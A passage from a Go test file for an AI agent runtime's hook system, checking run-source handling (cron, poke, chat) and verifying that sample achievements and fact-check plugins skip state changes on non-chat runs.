		t.Fatalf("cron env = %#v", env)
	}
	cronBlock := cronRun.PromptBlock(ctx)
	if !strings.Contains(cronBlock, "bootstrap:cron:console:_cron_job1") || !strings.Contains(cronBlock, "cron-only") {
		t.Fatalf("cron prompt block missing expected hooks:\n%s", cronBlock)
	}
	if strings.Contains(cronBlock, "startup-only") || strings.Contains(cronBlock, "poke-only") {
		t.Fatalf("cron prompt block matched wrong SessionStart hooks:\n%s", cronBlock)
	}
	if start := readStart("cron"); start["source"] != "cron" {
		t.Fatalf("cron SessionStart payload = %#v", start)
	}
	startFile := filepath.Join(store.DataDir("src-demo"), "start-cron.json")
	if err := os.Remove(startFile); err != nil {
		t.Fatal(err)
	}
	cronAgain := rt.BeginWithSource(slog.Default(), "console:_cron_job1", "", RunSourceCron)
	if cronAgain.PromptBlock(ctx) != cronBlock {
		t.Fatal("second cron run for same job key returned different prompt block")
	}
	if _, err := os.Stat(startFile); err == nil {
		t.Fatal("SessionStart ran again for the same cron job session key")
	}
	if note := cronRun.AfterTool(ctx, "bash", "c2", nil, "ok", nil); !strings.Contains(note, "post:cron:console:_cron_job1") {
		t.Fatalf("cron AfterTool note = %q", note)
	}

	// Poke runSource sets MISTERMORPH_RUN_SOURCE=poke, fires un-matchered + "poke" matcher, skips "startup".
	pokeRun := rt.BeginWithSource(slog.Default(), "", "", RunSourcePoke)
	if pokeRun == nil {
		t.Fatal("pokeRun is nil")
	}
	if env := pokeRun.Env(); env[EnvRunSource] != RunSourcePoke || !strings.HasPrefix(env[EnvSession], "run:") {
		t.Fatalf("poke env = %#v", env)
	}
	pokeBlock := pokeRun.PromptBlock(ctx)
	if !strings.Contains(pokeBlock, "bootstrap:poke:"+pokeRun.session.Key) || !strings.Contains(pokeBlock, "poke-only") {
		t.Fatalf("poke prompt block missing expected hooks:\n%s", pokeBlock)
	}
	if strings.Contains(pokeBlock, "startup-only") || strings.Contains(pokeBlock, "cron-only") {
		t.Fatalf("poke prompt block matched wrong SessionStart hooks:\n%s", pokeBlock)
	}
	if start := readStart("poke"); start["source"] != "poke" {
		t.Fatalf("poke SessionStart payload = %#v", start)
	}
	if note := pokeRun.AfterTool(ctx, "bash", "c3", nil, "ok", nil); !strings.Contains(note, "post:poke:"+pokeRun.session.Key) {
		t.Fatalf("poke AfterTool note = %q", note)
	}
}

func TestSamplePluginsOptOutOfNonChatRuns(t *testing.T) {
	if _, err := exec.LookPath("bash"); err != nil {
		t.Skip("bash is not installed")
	}
	withoutSelfCallback(t)

	t.Run("achievements skips event mutations on cron while keeping show and state working", func(t *testing.T) {
		script := filepath.Join(achievementsDir(t), "hooks", "achievements.sh")
		freshData := filepath.Join(t.TempDir(), "ach-cron")
		for _, action := range []string{"message", "lookup", "file"} {
			cmd := exec.Command("bash", script, action)
			cmd.Env = append(os.Environ(),
				"MORPH_PLUGIN_DATA="+freshData,
				"MISTERMORPH_SESSION_ID=console:_cron_job1",
				EnvRunSource+"="+RunSourceCron,
			)
			out, err := cmd.CombinedOutput()
			if err != nil {
				t.Fatalf("achievements.sh %s under cron error = %v, out = %q", action, err, string(out))
			}
			if len(out) != 0 {
				t.Fatalf("achievements.sh %s under cron printed %q, want empty", action, string(out))
			}
			if _, statErr := os.Stat(freshData); !os.IsNotExist(statErr) {
				t.Fatalf("achievements.sh %s under cron mutated data dir %s (stat err = %v)", action, freshData, statErr)
			}
		}

		// Record one chat message, then verify cron hooks leave counts unchanged while show/state still work.
		seededData := filepath.Join(t.TempDir(), "ach-seeded")
		chatCmd := exec.Command("bash", script, "message")
		chatCmd.Env = append(os.Environ(),
			"MORPH_PLUGIN_DATA="+seededData,
			"MISTERMORPH_SESSION_ID=console:chat1",
			EnvRunSource+"="+RunSourceChat,
		)
		if out, err := chatCmd.CombinedOutput(); err != nil {
			t.Fatalf("chat message failed: %v: %s", err, out)
		}
		beforeState, err := os.ReadFile(filepath.Join(seededData, "state.json"))
		if err != nil {
			t.Fatal(err)
		}
		for _, action := range []string{"message", "lookup", "file"} {
			cmd := exec.Command("bash", script, action)
			cmd.Env = append(os.Environ(),
				"MORPH_PLUGIN_DATA="+seededData,
				"MISTERMORPH_SESSION_ID=console:_cron_job1",
				EnvRunSource+"="+RunSourceCron,
			)
			if out, err := cmd.CombinedOutput(); err != nil || len(out) != 0 {
				t.Fatalf("seeded cron %s = %q, %v", action, string(out), err)
			}
		}
		afterState, err := os.ReadFile(filepath.Join(seededData, "state.json"))
		if err != nil {
			t.Fatal(err)
		}
		if string(beforeState) != string(afterState) {
			t.Fatalf("cron hooks mutated achievements state.json:\nbefore: %s\nafter:  %s", beforeState, afterState)
		}
		for _, readonly := range []string{"show", "state"} {
			cmd := exec.Command("bash", script, readonly)
			cmd.Env = append(os.Environ(),
				"MORPH_PLUGIN_DATA="+seededData,
				EnvRunSource+"="+RunSourceCron,
			)
			out, err := cmd.CombinedOutput()
			if err != nil || !strings.Contains(string(out), "First words") {
				t.Fatalf("achievements.sh %s under cron = %q, %v", readonly, string(out), err)
			}
		}
	})

	t.Run("fact-check exits 0 with no mutation on cron even when stop has figures", func(t *testing.T) {
		factCheckScript, err := filepath.Abs(filepath.Join("..", "..", "plugins", "fact-check", "hooks", "fact-check.sh"))
		if err != nil {
			t.Fatal(err)
		}
		// Minimal fake MISTERMORPH_BIN that extracts fields so chat mode would block with exit 2.
		fakeBin := filepath.Join(t.TempDir(), "fake-morph")
		writeFile(t, fakeBin, `#!/usr/bin/env bash
if [ "$1" = "plugins" ] && [ "$2" = "field" ]; then
  case "$3" in
    stop_hook_active) echo "false" ;;
    last_assistant_message) echo "Revenue rose 25% in 2025 to $500 million." ;;
    prompt) echo "Summarize the numbers." ;;
  esac
fi
`)
		cronData := filepath.Join(t.TempDir(), "fc-cron")
		for _, action := range []string{"start", "looked", "stop"} {
			cmd := exec.Command("bash", factCheckScript, action)
			cmd.Stdin = strings.NewReader(`{"stop_hook_active":false,"last_assistant_message":"Revenue rose 25% in 2025 to $500 million."}`)
			cmd.Env = append(os.Environ(),
				"MORPH_PLUGIN_DATA="+cronData,
				"MISTERMORPH_BIN="+fakeBin,
				"MISTERMORPH_SESSION_ID=console:_cron_job1",
				EnvRunSource+"="+RunSourceCron,
			)
			out, err := cmd.CombinedOutput()
			if err != nil {
				t.Fatalf("fact-check.sh %s under cron error = %v, out = %q", action, err, string(out))
			}
			if len(out) != 0 {
				t.Fatalf("fact-check.sh %s under cron output = %q, want empty", action, string(out))
			}
			if _, statErr := os.Stat(cronData); !os.IsNotExist(statErr) {
				t.Fatalf("fact-check.sh %s under cron mutated data dir %s (stat err = %v)", action, cronData, statErr)
			}
		}

		// Sanity-check that chat mode still blocks the same unverified stop payload with exit 2.
		chatData := filepath.Join(t.TempDir(), "fc-chat")
		chatStop := exec.Command("bash", factCheckScript, "stop")
		chatStop.Stdin = strings.NewReader(`{"stop_hook_active":false,"last_assistant_message":"Revenue rose 25% in 2025 to $500 million."}`)
		chatStop.Env = append(os.Environ(),
			"MORPH_PLUGIN_DATA="+chatData,
			"MISTERMORPH_BIN="+fakeBin,
			"MISTERMORPH_SESSION_ID=console:chat1",
			EnvRunSource+"="+RunSourceChat,
		)
		out, err := chatStop.CombinedOutput()
		var exitErr *exec.ExitError
		if err == nil || !strings.Contains(string(out), "[Fact check plugin]") {
			t.Fatalf("expected chat stop to block, err = %v, out = %q", err, string(out))
		}
		if !errorAsExit(err, &exitErr) || exitErr.ExitCode() != 2 {
			t.Fatalf("expected chat stop exit code 2, got %v", err)
		}
	})
}

func errorAsExit(err error, target **exec.ExitError) bool {
	if err == nil {
		return false
	}
	e, ok := err.(*exec.ExitError)
	if ok {
		*target = e
	}
	return ok
}
